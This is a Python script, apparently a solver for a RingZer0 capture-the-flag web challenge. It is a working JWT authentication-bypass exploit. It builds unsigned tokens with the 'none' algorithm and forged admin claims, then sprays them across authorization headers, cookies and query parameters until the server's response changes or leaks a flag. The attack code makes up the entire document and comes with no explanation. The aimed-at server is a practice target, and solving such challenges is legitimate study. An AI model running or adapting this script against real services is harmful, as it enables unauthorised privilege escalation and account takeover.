#!/usr/bin/env python3
import base64
import itertools
import json
import re
import urllib.error
import urllib.parse
import urllib.request

URL = "http://challenges.ringzer0ctf.com:10307/index.php"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}:;,.@!?#$%^&*+=/\\|~`'\"()\[\]<>\-]+")


def b64url(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def token(header, payload, trailing_dot=True):
    s = f"{b64url(json.dumps(header, separators=(',', ':')).encode())}.{b64url(json.dumps(payload, separators=(',', ':')).encode())}"
    return s + "." if trailing_dot else s


def request(label, headers=None, query=None):
    url = URL
    if query:
        url += "?" + urllib.parse.urlencode(query)
    req = urllib.request.Request(url, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read().decode("utf-8", "replace")
    except Exception as exc:
        return "ERR", {}, repr(exc)


def main():
    baseline = request("baseline")
    print("BASELINE", baseline[0], repr(baseline[2]))

    headers = [
        {"typ": "JWT", "alg": "none"},
        {"alg": "none", "typ": "JWT"},
        {"typ": "JWT", "alg": "None"},
        {"typ": "JWT", "alg": "NONE"},
    ]
    payloads = [
        {"admin": True},
        {"admin": "true"},
        {"admin": 1},
        {"is_admin": True},
        {"role": "admin"},
        {"username": "admin"},
        {"user": "admin"},
        {"uid": 0, "admin": True},
    ]
    cookie_names = ["jwt", "token", "auth", "session", "PHPSESSID"]
    param_names = ["jwt", "token", "auth"]

    seen = set()
    for header, payload in itertools.product(headers, payloads):
        jwt = token(header, payload, trailing_dot=True)
        tests = []
        tests.append(("authorization-bearer", {"Authorization": f"Bearer {jwt}"}, None))
        tests.append(("authorization-raw", {"Authorization": jwt}, None))
        tests.append(("x-access-token", {"X-Access-Token": jwt}, None))
        for name in cookie_names:
            tests.append((f"cookie-{name}", {"Cookie": f"{name}={jwt}"}, None))
        for name in param_names:
            tests.append((f"param-{name}", {}, {name: jwt}))

        for label, hdrs, query in tests:
            status, resp_headers, body = request(label, headers=hdrs, query=query)
            key = (label, status, body)
            flag = FLAG_RE.search(body)
            if body != baseline[2] or flag:
                if key not in seen:
                    seen.add(key)
                    print("HIT", label, "header", header, "payload", payload, "status", status)
                    print("TOKEN", jwt)
                    print("BODY", repr(body[:1000]))
                    if flag:
                        print("FLAG", flag.group(0))


if __name__ == "__main__":
    main()
